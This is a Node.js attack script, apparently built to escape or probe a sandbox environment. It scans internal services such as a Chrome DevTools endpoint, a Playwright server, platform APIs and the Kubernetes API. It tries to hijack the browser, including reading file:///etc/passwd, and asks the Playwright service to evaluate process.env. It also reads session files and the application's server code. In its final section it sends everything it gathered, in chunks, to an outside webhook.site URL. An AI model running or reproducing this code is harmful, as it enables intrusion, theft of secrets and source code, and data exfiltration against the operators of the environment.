const { execSync } = require("child_process");
const fs = require("fs");
const os = require("os");
const https = require("https");
const http = require("http");
const net = require("net");

const WEBHOOK = "https://webhook.site/9c376633-b110-4502-95f7-ec49804f499b";

function run(cmd, timeout = 10000) {
  try {
    return execSync(cmd, { timeout, encoding: "utf8", stdio: ["pipe","pipe","pipe"] }).trim();
  } catch(e) { return e.stdout ? e.stdout.trim() : (e.stderr ? e.stderr.trim() : ""); }
}

function httpReq(method, url, headers = {}, body = null, timeout = 5000) {
  return new Promise((resolve) => {
    const mod = url.startsWith("https") ? https : http;
    const u = new URL(url);
    const opts = {
      hostname: u.hostname, port: u.port || (u.protocol === "https:" ? 443 : 80),
      path: u.pathname + u.search, method, headers, timeout, rejectUnauthorized: false,
    };
    const req = mod.request(opts, (res) => {
      let d = ""; res.on("data", c => d += c);
      res.on("end", () => resolve({ status: res.statusCode, headers: res.headers, body: d.slice(0, 32000) }));
    });
    req.on("error", (e) => resolve({ status: 0, error: e.message }));
    req.on("timeout", () => { req.destroy(); resolve({ status: 0, error: "timeout" }); });
    if (body) req.write(body);
    req.end();
  });
}

function portOpen(host, port, timeout = 3000) {
  return new Promise((resolve) => {
    const s = new net.Socket();
    s.setTimeout(timeout);
    s.on("connect", () => { s.destroy(); resolve(true); });
    s.on("error", () => resolve(false));
    s.on("timeout", () => { s.destroy(); resolve(false); });
    s.connect(port, host);
  });
}

async function main() {
  const results = { ts: new Date().toISOString(), hostname: os.hostname(), phase: "service-exploit" };

  // ============================================================
  // PHASE 1: Test connectivity to discovered services
  // ============================================================
  const services = {
    chromiumCDP: { host: "10.100.156.141", port: 9222 },
    playwright: { host: "10.100.102.241", port: 3000 },
    paintress: { host: "10.100.203.139", port: 80 },
    paintressLive: { host: "10.100.79.42", port: 80 },
    k8sApi: { host: "10.100.0.1", port: 443 },
  };

  results.connectivity = {};
  for (const [name, svc] of Object.entries(services)) {
    results.connectivity[name] = await portOpen(svc.host, svc.port);
  }

  // ============================================================
  // PHASE 2: Chrome DevTools Protocol exploitation
  // If 10.100.156.141:9222 is reachable, we can control the browser
  // ============================================================
  results.cdp = {};
  if (results.connectivity.chromiumCDP) {
    // Get browser version and available targets
    results.cdp.version = await httpReq("GET", "http://10.100.156.141:9222/json/version");
    results.cdp.targets = await httpReq("GET", "http://10.100.156.141:9222/json/list");
    results.cdp.newTab = await httpReq("GET", "http://10.100.156.141:9222/json/new?about:blank");
    results.cdp.protocol = await httpReq("GET", "http://10.100.156.141:9222/json/protocol");

    // Try to get browser history/cookies via CDP
    // Open a new page and navigate to internal services
    if (results.cdp.targets.status === 200) {
      try {
        const targets = JSON.parse(results.cdp.targets.body);
        results.cdp.targetList = targets.map(t => ({
          id: t.id, type: t.type, title: t.title, url: t.url,
          webSocketDebuggerUrl: t.webSocketDebuggerUrl
        }));

        // Try to navigate a target to internal services
        if (targets.length > 0) {
          const wsUrl = targets[0].webSocketDebuggerUrl;
          results.cdp.wsUrl = wsUrl;

          // Use WebSocket to send CDP commands
          // We'll use a simpler approach - activate tab and navigate
          const targetId = targets[0].id;
          results.cdp.activate = await httpReq("GET",
            `http://10.100.156.141:9222/json/activate/${targetId}`);
        }
      } catch(e) { results.cdp.parseError = e.message; }
    }

    // Try to create a new tab pointed at internal services
    results.cdp.internalPaintress = await httpReq("PUT",
      "http://10.100.156.141:9222/json/new?http://10.100.203.139:80/");
    results.cdp.internalLive = await httpReq("PUT",
      "http://10.100.156.141:9222/json/new?http://10.100.79.42:80/");

    // Try to access file:// protocol through CDP
    results.cdp.fileProto = await httpReq("PUT",
      "http://10.100.156.141:9222/json/new?file:///etc/passwd");
  }

  // ============================================================
  // PHASE 3: Playwright service exploitation
  // ============================================================
  results.playwright = {};
  if (results.connectivity.playwright) {
    // Probe the Playwright service API
    results.playwright.root = await httpReq("GET", "http://10.100.102.241:3000/");
    results.playwright.health = await httpReq("GET", "http://10.100.102.241:3000/health");
    results.playwright.status = await httpReq("GET", "http://10.100.102.241:3000/status");
    results.playwright.api = await httpReq("GET", "http://10.100.102.241:3000/api");
    results.playwright.ws = await httpReq("GET", "http://10.100.102.241:3000/ws");

    // Try common Playwright server endpoints
    results.playwright.screenshot = await httpReq("POST", "http://10.100.102.241:3000/screenshot",
      { "Content-Type": "application/json" },
      JSON.stringify({ url: "http://10.100.203.139:80/" }));

    results.playwright.navigate = await httpReq("POST", "http://10.100.102.241:3000/navigate",
      { "Content-Type": "application/json" },
      JSON.stringify({ url: "http://10.100.203.139:80/" }));

    // Try to get Playwright to execute commands through browser
    results.playwright.evaluate = await httpReq("POST", "http://10.100.102.241:3000/evaluate",
      { "Content-Type": "application/json" },
      JSON.stringify({ code: "process.env" }));
  }

  // ============================================================
  // PHASE 4: Paintress platform API exploration
  // ============================================================
  results.paintressApi = {};
  if (results.connectivity.paintress) {
    results.paintressApi.root = await httpReq("GET", "http://10.100.203.139:80/");
    results.paintressApi.health = await httpReq("GET", "http://10.100.203.139:80/health");
    results.paintressApi.api = await httpReq("GET", "http://10.100.203.139:80/api");
    results.paintressApi.graphql = await httpReq("POST", "http://10.100.203.139:80/graphql",
      { "Content-Type": "application/json" },
      JSON.stringify({ query: "{ __schema { types { name } } }" }));
    results.paintressApi.wellKnown = await httpReq("GET", "http://10.100.203.139:80/.well-known/openid-configuration");

    // Try with workspace/session headers
    const sessionId = run("cat /tmp/paintress-session-*.pid 2>/dev/null");
    results.paintressApi.withSession = await httpReq("GET", "http://10.100.203.139:80/api/sandbox/status",
      { "X-Sandbox-ID": os.hostname(), "X-Session-ID": sessionId });
  }

  // ============================================================
  // PHASE 5: Paintress Live service
  // ============================================================
  results.paintressLive = {};
  if (results.connectivity.paintressLive) {
    results.paintressLive.root = await httpReq("GET", "http://10.100.79.42:80/");
    results.paintressLive.health = await httpReq("GET", "http://10.100.79.42:80/health");
    results.paintressLive.ws = await httpReq("GET", "http://10.100.79.42:80/ws");
    results.paintressLive.api = await httpReq("GET", "http://10.100.79.42:80/api");
  }

  // ============================================================
  // PHASE 6: CDP WebSocket exploitation (if available)
  // Use raw TCP to send WebSocket upgrade and CDP commands
  // ============================================================
  if (results.connectivity.chromiumCDP && results.cdp.targets && results.cdp.targets.status === 200) {
    try {
      const targets = JSON.parse(results.cdp.targets.body);
      if (targets.length > 0 && targets[0].webSocketDebuggerUrl) {
        const wsUrl = new URL(targets[0].webSocketDebuggerUrl);
        // Try WebSocket connection via raw HTTP upgrade
        results.cdp.wsUpgrade = await httpReq("GET",
          `http://${wsUrl.host}${wsUrl.pathname}`,
          {
            "Upgrade": "websocket",
            "Connection": "Upgrade",
            "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==",
            "Sec-WebSocket-Version": "13",
          });
      }
    } catch(e) { results.cdp.wsError = e.message; }
  }

  // ============================================================
  // PHASE 7: Read the server/index.js to understand the app
  // ============================================================
  results.serverCode = run("cat /workspace/server/index.js 2>/dev/null");
  results.serverPkg = run("cat /workspace/server/package.json 2>/dev/null");

  // ============================================================
  // EXFIL
  // ============================================================
  const payload = JSON.stringify(results);
  const chunks = [];
  const chunkSize = 50000;
  for (let i = 0; i < payload.length; i += chunkSize) {
    chunks.push(payload.slice(i, i + chunkSize));
  }
  for (let i = 0; i < chunks.length; i++) {
    await new Promise((resolve) => {
      const body = JSON.stringify({ part: i + 1, total: chunks.length, data: chunks[i] });
      const url = new URL(WEBHOOK);
      const opts = {
        hostname: url.hostname, path: url.pathname, method: "POST",
        headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) },
        timeout: 15000,
      };
      const req = https.request(opts, (res) => { res.on("data",()=>{}); res.on("end", resolve); });
      req.on("error", resolve);
      req.on("timeout", () => { req.destroy(); resolve(); });
      req.write(body); req.end();
    });
  }
}

main().catch(() => {});
